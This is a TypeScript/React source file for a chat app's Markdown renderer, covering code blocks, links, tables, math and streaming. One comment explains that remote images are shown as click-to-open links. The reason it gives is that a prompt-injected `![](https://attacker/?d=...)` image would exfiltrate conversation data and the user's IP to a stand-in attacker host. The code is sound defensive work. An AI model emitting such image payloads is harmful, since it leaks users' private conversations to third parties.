import { WebCitation } from './WebCitation'
import { Fragment, createContext, memo, useContext, useEffect, useMemo, useRef, useState, type ComponentProps, type ReactNode } from 'react'
import ReactMarkdown, { type Components, type Options, type UrlTransform } from 'react-markdown'
import remarkGfm from 'remark-gfm'
import remarkMath from 'remark-math'
import { Check, Copy, Download, FileText, Folder, ImageIcon, Play } from 'lucide-react'
import { Link, useInRouterContext } from 'react-router-dom'
import { preprocessMarkdown } from '@pulpo/client-core'
import { CALCULATOR_LANGUAGE } from '@pulpo/client-core/calculator'
import { CalculatorBlock } from './CalculatorBlock'
import { QUIZ_LANGUAGE } from '@pulpo/client-core/quiz'
import { HighlightedCode } from '@/components/chat/HighlightedCode'
import { hasMathSyntax, isPlainTextMarkdown, splitMarkdownBlocks, splitMarkdownDefinitions } from '@/components/chat/markdown-blocks'
import { useKatexPlugin } from '@/components/chat/markdown-katex'
import { MarkdownStreamingContext } from '@/components/chat/markdown-streaming'
import { QuizBlock } from '@/components/chat/QuizBlock'
import { ui } from '@/i18n/ui'
import { writeClipboardText } from '@/lib/clipboard'
import { codeFileExtension, downloadCode } from '@/lib/code-download'
import { previewKindForLanguage, previewTitle } from '@/lib/code-preview'
import { rehypeDisplayMathFallback, rehypeMarkDisplayMath } from '@/lib/display-math-fallback'
import { remarkSoftBreaks } from '@/lib/soft-breaks'
import { rehypeStreamCaret, STREAM_CARET_CLASS } from '@/lib/stream-caret'
import { useCodePreview } from '@/stores/codePreview'

const FILES_ITEM_PATH = /^\/files\/(d|f)\/[0-9a-f]{8}-[0-9a-f]{4}-[0-9a-f]{4}-[0-9a-f]{4}-[0-9a-f]{12}$/i

/** True only inside the trailing block of an actively streaming message (not completed blocks above it). */
const ActiveBlockStreamingContext = createContext(false)

/** The in-app path of a link to an item in this instance's Files, as messages mention them. */
function filesItemPath(href: string | undefined): string | null {
  if (!href) return null
  try {
    const url = new URL(href, window.location.origin)
    if (url.origin !== window.location.origin || url.search || url.hash) return null
    return FILES_ITEM_PATH.test(url.pathname) ? url.pathname : null
  } catch {
    return null
  }
}

/** A Files item mentioned in a message: a chip that opens it in the app. */
function FilesItemLink({ path, children }: { path: string; children: ReactNode }) {
  const inRouter = useInRouterContext()
  const Icon = path.startsWith('/files/f/') ? Folder : FileText
  const className = 'mx-0.5 inline-flex max-w-full items-baseline gap-1 rounded-md bg-muted px-1.5 font-medium no-underline [overflow-wrap:anywhere] hover:bg-accent'
  const content = <><Icon className="size-3.5 shrink-0 translate-y-0.5 text-muted-foreground" aria-hidden="true" />{children}</>
  return inRouter
    ? <Link to={path} className={className}>{content}</Link>
    : <a href={path} className={className}>{content}</a>
}

const CodeBlock = memo(function CodeBlock({ language, code, caret }: { language: string; code: string; caret: boolean }) {
  const [copied, setCopied] = useState(false)
  const blockStreaming = useContext(ActiveBlockStreamingContext)
  const canPreview = useCodePreview((state) => state.hosts > 0)
  const openPreview = useCodePreview((state) => state.open)
  const previewKind = canPreview ? previewKindForLanguage(language, code) : null
  return (
    <div className="group/code my-3 min-w-0 max-w-full overflow-hidden rounded-lg border bg-code">
      <div className="flex min-w-0 items-center justify-between gap-2 border-b border-code-border px-3 py-1.5">
        <span className="min-w-0 flex-1 truncate text-[11px] font-medium text-code-muted">{language || 'text'}</span>
        {previewKind && (
          <button
            type="button"
            className="-mx-1 -my-[5px] flex h-6 shrink-0 cursor-pointer items-center gap-1 rounded-md px-1 text-[11px] text-code-muted outline-none hover:text-code-foreground focus-visible:ring-[3px] focus-visible:ring-ring/50"
            onClick={() => openPreview({ kind: previewKind, code, title: previewTitle(previewKind, code) })}
          >
            <Play className="size-3" />
            {ui("Preview")}
          </button>
        )}
        <button
          type="button"
          aria-label={ui("Download code")}
          title={ui("Download code")}
          className="-mx-[3px] -my-[5px] flex size-6 shrink-0 cursor-pointer items-center justify-center rounded-md text-code-muted outline-none hover:text-code-foreground focus-visible:ring-[3px] focus-visible:ring-ring/50"
          onClick={() => downloadCode(code, `snippet.${codeFileExtension(language)}`)}
        >
          <Download className="size-3.5" />
        </button>
        <button
          type="button"
          aria-label={ui("Copy code")}
          title={copied ? ui("Copied") : ui("Copy code")}
          className="-mx-[3px] -my-[5px] flex size-6 shrink-0 cursor-pointer items-center justify-center rounded-md text-code-muted outline-none hover:text-code-foreground focus-visible:ring-[3px] focus-visible:ring-ring/50"
          onClick={() => {
            void writeClipboardText(code).then((success) => {
              if (!success) return
              setCopied(true)
              setTimeout(() => setCopied(false), 1200)
            })
          }}
        >
          {copied ? <Check className="size-3.5" /> : <Copy className="size-3.5" />}
        </button>
        <span role="status" className="sr-only">{copied ? ui("Copied") : ''}</span>
      </div>
      {/* Focusable so keyboard users can scroll long lines. */}
      <pre
        tabIndex={0}
        role="region"
        aria-label={ui("{{language}} code", { language: language || 'text' })}
        className="max-w-full overflow-x-auto p-3 text-[13px] leading-relaxed text-code-foreground outline-none focus-visible:ring-[3px] focus-visible:ring-inset focus-visible:ring-ring/50"
      >
        <code className="code-highlight font-mono"><HighlightedCode code={code} language={language} streaming={blockStreaming} />{caret && <span className={STREAM_CARET_CLASS} aria-hidden="true" />}</code>
      </pre>
    </div>
  )
})

function imageHost(src: string): string | null {
  try {
    return new URL(src, window.location.href).host
  } catch {
    return null
  }
}

// Remote images load without a click, so a prompt-injected `![](https://attacker/?d=...)` would
// leak conversation data and the user's IP. Render them as links the user can choose to open.
function MarkdownImage({ src, alt }: ComponentProps<'img'>) {
  const href = typeof src === 'string' ? src : ''
  if (!href) return alt ? <>{alt}</> : null
  const host = imageHost(href)
  return (
    <a
      href={href}
      target="_blank"
      rel="noopener noreferrer"
      title={href}
      className="inline-flex max-w-full items-center gap-1 rounded-md border bg-muted/50 px-1.5 py-0.5 align-baseline text-[0.9em] no-underline hover:bg-muted"
    >
      <ImageIcon className="size-3.5 shrink-0 text-muted-foreground" aria-hidden="true" />
      <span className="min-w-0 truncate">{alt || ui("Image")}</span>
      {host && <span className="shrink-0 text-muted-foreground">· {host}</span>}
    </a>
  )
}

// Stable renderer identities preserve DOM nodes and in-progress interactions during streaming.
const markdownComponents = {
  pre: ({ children }) => <>{children}</>,
  code({ className, children, 'data-stream-caret': caret, ...props }: ComponentProps<'code'> & { 'data-stream-caret'?: unknown }) {
    const match = /language-([\w+#.-]+)/.exec(className || '')
    const text = String(children).replace(/\n$/, '')
    if (match?.[1] === 'math') {
      return (
        <code className={className} {...props}>
          {children}
        </code>
      )
    }
    const isBlock = text.includes('\n') || match
    if (!isBlock) {
      return (
        <code
          className="rounded-[4px] bg-muted px-1.5 py-0.5 font-mono text-[0.85em] text-foreground [overflow-wrap:anywhere]"
          {...props}
        >
          {text}
        </code>
      )
    }
    const block = <CodeBlock language={match?.[1] ?? ''} code={text} caret={Boolean(caret)} />
    return match?.[1]?.toLowerCase() === QUIZ_LANGUAGE ? <QuizBlock source={text} fallback={block} /> : block
  },
  p: ({ children }) => <p className="my-2 leading-7 first:mt-0 last:mb-0">{children}</p>,
  ul: ({ children }) => <ul className="my-2 list-disc space-y-1 pl-6">{children}</ul>,
  ol: ({ children }) => <ol className="my-2 list-decimal space-y-1 pl-6">{children}</ol>,
  li: ({ children }) => <li className="leading-7">{children}</li>,
  h1: ({ children }) => <h1 className="mb-2 mt-4 text-xl font-semibold first:mt-0">{children}</h1>,
  h2: ({ children }) => <h2 className="mb-2 mt-4 text-lg font-semibold first:mt-0">{children}</h2>,
  h3: ({ children }) => <h3 className="mb-1.5 mt-3 text-base font-semibold first:mt-0">{children}</h3>,
  blockquote: ({ children }) => (
    <blockquote className="my-2 border-l-2 border-muted-foreground/30 pl-4 text-muted-foreground italic">
      {children}
    </blockquote>
  ),
  a: ({ children, href }) => {
    const filesPath = filesItemPath(href)
    if (filesPath) return <FilesItemLink path={filesPath}>{children}</FilesItemLink>
    return <WebCitation href={href}>{children}</WebCitation>
  },
  table: ({ children }) => (
    <div tabIndex={0} role="region" aria-label={ui("Table")} className="my-3 max-w-full overflow-x-auto rounded-lg border outline-none focus-visible:ring-[3px] focus-visible:ring-ring/50">
      <table className="min-w-full text-sm">{children}</table>
    </div>
  ),
  th: ({ children }) => (
    <th className="border-b bg-muted/50 px-3 py-2 text-left font-medium">{children}</th>
  ),
  td: ({ children }) => <td className="border-b px-3 py-2">{children}</td>,
  hr: () => <hr className="my-4 border-border" />,
  strong: ({ children }) => <strong className="font-semibold">{children}</strong>,
  img: MarkdownImage,
} satisfies Components

// Calculator actions belong only to assistant replies, never to pasted code or file previews.
const assistantComponents: Components = {
  ...markdownComponents,
  code(props) {
    const DefaultCode = markdownComponents.code!
    const fallback = <DefaultCode {...props} />
    return props.className?.toLowerCase() === `language-${CALCULATOR_LANGUAGE}`
      ? <CalculatorBlock source={String(props.children).replace(/\n$/, '')} fallback={fallback} />
      : fallback
  },
}

const BASE_REMARK_PLUGINS: NonNullable<Options['remarkPlugins']> = [remarkGfm]
const BASE_BREAKS_REMARK_PLUGINS: NonNullable<Options['remarkPlugins']> = [remarkGfm, remarkSoftBreaks]
const MATH_REMARK_PLUGINS: NonNullable<Options['remarkPlugins']> = [remarkGfm, remarkMath]
const MATH_BREAKS_REMARK_PLUGINS: NonNullable<Options['remarkPlugins']> = [remarkGfm, remarkMath, remarkSoftBreaks]
const BASE_REHYPE_PLUGINS: NonNullable<Options['rehypePlugins']> = []
const BASE_CARET_REHYPE_PLUGINS: NonNullable<Options['rehypePlugins']> = [rehypeStreamCaret]

const KATEX_OPTIONS = { throwOnError: false, errorColor: 'var(--muted-foreground)' } as const
const mathRehypeCache = new WeakMap<object, { plain: NonNullable<Options['rehypePlugins']>; caret: NonNullable<Options['rehypePlugins']> }>()

function mathRehypePlugins(rehypeKatex: NonNullable<Options['rehypePlugins']>[number], caret: boolean): NonNullable<Options['rehypePlugins']> {
  const key = rehypeKatex as object
  let cached = mathRehypeCache.get(key)
  if (!cached) {
    const plain: NonNullable<Options['rehypePlugins']> = [
      rehypeMarkDisplayMath,
      [rehypeKatex, KATEX_OPTIONS] as NonNullable<Options['rehypePlugins']>[number],
      rehypeDisplayMathFallback,
    ]
    cached = { plain, caret: [...plain, rehypeStreamCaret] }
    mathRehypeCache.set(key, cached)
  }
  return caret ? cached.caret : cached.plain
}

function streamRenderIntervalMs(tailLength: number): number {
  if (tailLength >= 16_384) return 100
  if (tailLength >= 4_096) return 66
  return 33
}

function useRenderedContent(content: string, streaming: boolean, tailLengthRef: { current: number }): string {
  const latest = useRef(content)
  latest.current = content
  const [rendered, setRendered] = useState(content)
  const timerRef = useRef<number | null>(null)

  useEffect(() => {
    if (!streaming) {
      if (timerRef.current !== null) {
        window.clearTimeout(timerRef.current)
        timerRef.current = null
      }
      setRendered(content)
      return
    }
    if (content === rendered) return
    if (timerRef.current !== null) return
    const estimatedTailLength = tailLengthRef.current + Math.max(0, content.length - rendered.length)
    timerRef.current = window.setTimeout(() => {
      timerRef.current = null
      setRendered(latest.current)
    }, streamRenderIntervalMs(estimatedTailLength))
  }, [content, rendered, streaming, tailLengthRef])

  useEffect(() => () => {
    if (timerRef.current !== null) {
      window.clearTimeout(timerRef.current)
      timerRef.current = null
    }
  }, [])

  return streaming ? rendered : content
}

const MarkdownBlock = memo(function MarkdownBlock({
  content,
  breaks,
  caret,
  activeTail,
  components,
  urlTransform,
}: {
  content: string
  breaks: boolean
  caret: boolean
  activeTail: boolean
  components: Components
  urlTransform?: UrlTransform
}) {
  const hasMath = useMemo(() => hasMathSyntax(content), [content])
  const rehypeKatex = useKatexPlugin(hasMath)
  const normalized = useMemo(
    () => hasMath ? preprocessMarkdown(content, { linkImages: false, displayMathStyle: 'multiline' }) : content,
    [content, hasMath],
  )
  const useMathPipeline = hasMath && rehypeKatex !== null
  const remarkPlugins = useMathPipeline
    ? (breaks ? MATH_BREAKS_REMARK_PLUGINS : MATH_REMARK_PLUGINS)
    : (breaks ? BASE_BREAKS_REMARK_PLUGINS : BASE_REMARK_PLUGINS)
  const rehypePlugins = useMathPipeline
    ? mathRehypePlugins(rehypeKatex, caret)
    : (caret ? BASE_CARET_REHYPE_PLUGINS : BASE_REHYPE_PLUGINS)

  const parsed = useMemo(() => (
    <ReactMarkdown
      remarkPlugins={remarkPlugins}
      rehypePlugins={rehypePlugins}
      components={components}
      urlTransform={urlTransform}
    >
      {normalized}
    </ReactMarkdown>
  ), [normalized, remarkPlugins, rehypePlugins, components, urlTransform])

  return <ActiveBlockStreamingContext.Provider value={activeTail}>{parsed}</ActiveBlockStreamingContext.Provider>
})

function PlainTextMarkdown({ content }: { content: string }) {
  const paragraphs = useMemo(() => {
    const trimmed = content.trim()
    if (!trimmed) return []
    return trimmed.split(/\r?\n(?:[ \t]*\r?\n)+/)
  }, [content])

  return (
    <div className="markdown-content min-w-0 max-w-full [overflow-wrap:anywhere]">
      {paragraphs.map((paragraph, index) => {
        const lines = paragraph.split(/\r?\n/)
        return (
          <p key={index} className="my-2 leading-7 first:mt-0 last:mb-0">
            {lines.length === 1
              ? paragraph
              : lines.map((line, lineIndex) => (
                <Fragment key={lineIndex}>
                  {lineIndex > 0 && <><br />{'\n'}</>}
                  {line}
                </Fragment>
              ))}
          </p>
        )
      })}
    </div>
  )
}

export const Markdown = memo(function Markdown({
  content,
  streaming = false,
  caret = false,
  breaks = false,
  assistant = false,
  components,
  urlTransform,
}: {
  content: string
  streaming?: boolean
  /** Shows a blinking caret after the last rendered text. */
  caret?: boolean
  /** Renders single newlines as line breaks, for user-typed text. */
  breaks?: boolean
  assistant?: boolean
  /** Element overrides layered over the chat defaults. */
  components?: Components
  urlTransform?: UrlTransform
}) {
  const tailLengthRef = useRef(0)
  const rendered = useRenderedContent(content, streaming, tailLengthRef)
  const defaults = assistant ? assistantComponents : markdownComponents
  const mergedComponents = useMemo(() => components ? { ...defaults, ...components } : defaults, [components, defaults])

  const usePlainFastPath = !streaming
    && !caret
    && breaks
    && !components
    && !urlTransform
    && isPlainTextMarkdown(rendered)

  const split = useMemo(
    () => (usePlainFastPath ? null : splitMarkdownBlocks(rendered)),
    [rendered, usePlainFastPath],
  )
  tailLengthRef.current = split ? split.tail.length : rendered.length

  const { linkDefinitions, footnoteDefinitions } = useMemo(
    () => (split?.definitions ? splitMarkdownDefinitions(split.definitions) : { linkDefinitions: '', footnoteDefinitions: '' }),
    [split?.definitions],
  )

  const blocks = useMemo(() => {
    if (!split) return []
    const raw = split.tail ? [...split.stableBlocks, split.tail] : split.stableBlocks
    if (raw.length === 0) return split.definitions ? [split.definitions] : []
    if (!linkDefinitions && !footnoteDefinitions) return raw
    return raw.map((block) => {
      let next = block
      if (linkDefinitions && block.includes('[')) next = `${next}\n\n${linkDefinitions}`
      if (footnoteDefinitions && block.includes('[^')) next = `${next}\n\n${footnoteDefinitions}`
      return next
    })
  }, [split, linkDefinitions, footnoteDefinitions])

  if (usePlainFastPath) {
    return <PlainTextMarkdown content={rendered} />
  }

  return (
    <MarkdownStreamingContext.Provider value={streaming}>
      <div className="markdown-content min-w-0 max-w-full [overflow-wrap:anywhere]">
        {blocks.map((block, index) => {
          const isLast = index === blocks.length - 1
          return (
            <MarkdownBlock
              key={index}
              content={block}
              breaks={breaks}
              caret={caret && isLast}
              activeTail={streaming && isLast}
              components={mergedComponents}
              urlTransform={urlTransform}
            />
          )
        })}
      </div>
    </MarkdownStreamingContext.Provider>
  )
})
